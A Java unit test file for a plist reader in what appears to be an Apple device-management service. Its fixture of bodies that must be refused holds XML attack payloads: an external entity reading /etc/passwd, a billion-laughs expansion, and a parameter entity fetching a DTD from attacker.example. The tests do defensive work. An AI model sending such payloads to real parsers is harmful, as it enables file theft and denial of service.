package com.korur.oba.connect.apple.helper;

// 2. Third-party
import com.dd.plist.NSDictionary;
import com.dd.plist.NSString;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Nested;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.extension.ExtendWith;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.Arguments;
import org.junit.jupiter.params.provider.MethodSource;
import org.mockito.ArgumentCaptor;
import org.mockito.Mock;
import org.mockito.junit.jupiter.MockitoExtension;

import static org.assertj.core.api.Assertions.assertThat;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.ArgumentMatchers.anyString;
import static org.mockito.ArgumentMatchers.eq;
import static org.mockito.Mockito.atLeastOnce;
import static org.mockito.Mockito.verify;

// 3. Java SDK
import java.net.URI;
import java.nio.charset.StandardCharsets;
import java.util.List;
import java.util.stream.Stream;

// 4. Internal
import com.korur.oba.connect.apple.constant.validator.AppleMdmRequestValidatorLogConstant;
import com.korur.oba.connect.apple.exception.ExceptionDomainAppleError;
import com.korur.oba.connect.apple.fixture.UlakMdmPlistTestData;
import com.korur.oba.connect.apple.properties.ApplePlatformSettings;
import com.korur.oba.connect.apple.service.AppleConnectionQueryService;
import com.korur.oba.connect.apple.validator.AppleMdmRequestValidator;
import com.korur.oba.dojo.exception.internal.business.BadRequestException;
import com.korur.oba.dojo.logging.enums.LogLayer;
import com.korur.oba.dojo.logging.enums.LogPrefix;
import com.korur.oba.dojo.logging.service.LoggingService;

/**
 * Unit tests of reading a Mac's property list message.
 *
 * @docType TEST
 * @author Merthan Tukus
 * @since 2026-12-20
 * @updated 2026-12-20
 */
@ExtendWith(MockitoExtension.class)
@DisplayName("Reading a Mac's property list message")
class AppleMdmPlistHelperUnitTest {

    private static final String SECRET_MARKER = "secret-marker-7f3a";
    private static final String PLIST_START = "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n";
    private static final String APPLE_DOCTYPE = "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
            + "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n";

    @Mock
    private AppleConnectionQueryService appleConnectionQueryService;

    @Mock
    private LoggingService loggingService;

    private AppleMdmPlistHelper helper;

    @BeforeEach
    void setUp() {
        AppleMdmRequestValidator validator = new AppleMdmRequestValidator(
                new ApplePlatformSettings(null, null, URI.create("https://mdm.example.com")),
                appleConnectionQueryService, loggingService);
        helper = new AppleMdmPlistHelper(validator, loggingService);
    }

    /** Bodies that must be refused, each with the check it fails. */
    static Stream<Arguments> refusedBodies() {
        String entityBody = PLIST_START
                + "<!DOCTYPE plist [<!ENTITY secret SYSTEM \"file:///etc/passwd\">]>\n"
                + "<plist version=\"1.0\"><dict><key>MessageType</key><string>&secret;</string></dict></plist>";
        String billionLaughs = PLIST_START
                + "<!DOCTYPE plist [<!ENTITY a \"aaaaaaaaaa\"><!ENTITY b \"&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;\">]>\n"
                + "<plist version=\"1.0\"><dict><key>MessageType</key><string>&b;</string></dict></plist>";
        String parameterEntity = PLIST_START
                + "<!DOCTYPE plist [<!ENTITY % remote SYSTEM \"http://attacker.example/x.dtd\"> %remote;]>\n"
                + "<plist version=\"1.0\"><dict/></plist>";
        StringBuilder deep = new StringBuilder(PLIST_START + "<plist version=\"1.0\"><dict><key>k</key>");
        for (int level = 0; level < 40; level++) {
            deep.append("<array>");
        }
        for (int level = 0; level < 40; level++) {
            deep.append("</array>");
        }
        deep.append("</dict></plist>");
        return Stream.of(
                Arguments.of("binary plist", "bplist00" + SECRET_MARKER,
                        AppleMdmRequestValidatorLogConstant.REASON_BINARY_PLIST),
                Arguments.of("not XML", "MessageType=" + SECRET_MARKER,
                        AppleMdmRequestValidatorLogConstant.REASON_MALFORMED_XML),
                Arguments.of("unclosed element", PLIST_START + "<plist><dict><key>" + SECRET_MARKER,
                        AppleMdmRequestValidatorLogConstant.REASON_MALFORMED_XML),
                Arguments.of("external entity", entityBody,
                        AppleMdmRequestValidatorLogConstant.REASON_ENTITY_DECLARATIONS),
                Arguments.of("entity expansion", billionLaughs,
                        AppleMdmRequestValidatorLogConstant.REASON_ENTITY_DECLARATIONS),
                Arguments.of("external parameter entity", parameterEntity,
                        AppleMdmRequestValidatorLogConstant.REASON_ENTITY_DECLARATIONS),
                Arguments.of("too deep", deep.toString(), AppleMdmRequestValidatorLogConstant.REASON_TOO_DEEP),
                Arguments.of("array at the top", PLIST_START + APPLE_DOCTYPE
                        + "<plist version=\"1.0\"><array><string>" + SECRET_MARKER + "</string></array></plist>",
                        AppleMdmRequestValidatorLogConstant.REASON_NOT_A_DICTIONARY),
                Arguments.of("integer that is not a number", PLIST_START + "<plist version=\"1.0\"><dict><key>k</key>"
                        + "<integer>" + SECRET_MARKER + "</integer></dict></plist>",
                        AppleMdmRequestValidatorLogConstant.REASON_NOT_A_DICTIONARY));
    }

    @Nested
    @DisplayName("readMessage")
    class ReadMessage {

        @Test
        @DisplayName("A message as a Mac writes it, with Apple's document type line, is read as a dictionary")
        void appleMessage_returnsDictionary() {
            // Arrange
            byte[] body = UlakMdmPlistTestData.body(UlakMdmPlistTestData.message("Authenticate",
                    "SerialNumber", "C02TEST", "UDID", "0000-1111"));

            // Act
            NSDictionary message = helper.readMessage(body);

            // Assert
            assertEquals(new NSString("Authenticate"), message.objectForKey("MessageType"));
            assertEquals(new NSString("C02TEST"), message.objectForKey("SerialNumber"));
            assertThat(new String(body, StandardCharsets.UTF_8)).contains("<!DOCTYPE plist PUBLIC");
        }

        @Test
        @DisplayName("A message without a document type line is read too")
        void messageWithoutDoctype_returnsDictionary() {
            // Arrange
            byte[] body = (PLIST_START + "<plist version=\"1.0\"><dict><key>MessageType</key>"
                    + "<string>CheckOut</string></dict></plist>").getBytes(StandardCharsets.UTF_8);

            // Act
            NSDictionary message = helper.readMessage(body);

            // Assert
            assertEquals(new NSString("CheckOut"), message.objectForKey("MessageType"));
        }

        @ParameterizedTest(name = "{0}")
        @MethodSource("com.korur.oba.connect.apple.helper.AppleMdmPlistHelperUnitTest#refusedBodies")
        @DisplayName("A body that fails a reading check is refused with 400, and the log names the check, never the body")
        void refusedBody_throwsBadRequestWithoutLoggingBody(String scenario, String body, String reason) {
            // Act
            BadRequestException refusal = assertThrows(BadRequestException.class,
                    () -> helper.readMessage(body.getBytes(StandardCharsets.UTF_8)), scenario);

            // Assert
            assertEquals(ExceptionDomainAppleError.API_APPLE_MDM_MESSAGE_UNREADABLE.getCode(), refusal.getErrorCode());
            verify(loggingService).info(any(LogPrefix.class), eq(LogLayer.VALIDATOR),
                    eq(AppleMdmRequestValidatorLogConstant.MESSAGE_REFUSED), eq(reason));
            ArgumentCaptor<Object> logArguments = ArgumentCaptor.forClass(Object.class);
            verify(loggingService, atLeastOnce()).info(any(LogPrefix.class), any(LogLayer.class), anyString(),
                    logArguments.capture());
            List<Object> logged = logArguments.getAllValues();
            assertThat(logged.toString()).doesNotContain(SECRET_MARKER).doesNotContain("passwd");
        }
    }
}
